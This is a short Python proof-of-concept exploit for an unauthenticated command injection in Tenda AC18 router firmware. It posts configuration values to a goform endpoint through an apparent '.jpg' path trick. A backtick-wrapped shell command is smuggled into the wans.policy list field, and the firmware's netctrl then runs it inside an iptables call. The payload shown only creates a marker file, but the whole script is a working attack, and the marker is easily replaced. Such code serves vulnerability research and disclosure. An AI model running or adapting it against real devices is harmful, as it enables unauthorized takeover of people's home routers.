#!/usr/bin/env python3
"""Tenda AC18 V15.03.05.19 - unauthenticated command injection via wans.policy.*.

Writes a policy entry whose start value contains a shell payload; netctrl later
interpolates it into an iptables command.  Only use against a device you own or are
authorized to test.
"""
import sys
import urllib.parse
import urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://192.168.0.1"
MARKER = "/tmp/ac18-policy"


def setcfm(pairs):
    q = "&".join(f"{k}={urllib.parse.quote(v)}" for k, v in pairs)
    req = urllib.request.Request(f"{BASE}/goform/setcfm/x.jpg?{q}")
    with urllib.request.urlopen(req, timeout=10) as r:
        print(r.status, r.read(80))


if __name__ == "__main__":
    print("control:")
    setcfm([("name0", "wans.policy.listnum"), ("value0", "1"),
            ("name1", "wans.policy.list1"), ("value1", "192.168.0.10,192.168.0.20,192.168.0.0/24")])
    print("trigger:")
    setcfm([("name0", "wans.policy.listnum"), ("value0", "1"),
            ("name1", "wans.policy.list1"), ("value1", f"`touch {MARKER}`,192.168.0.20,192.168.0.0/24")])
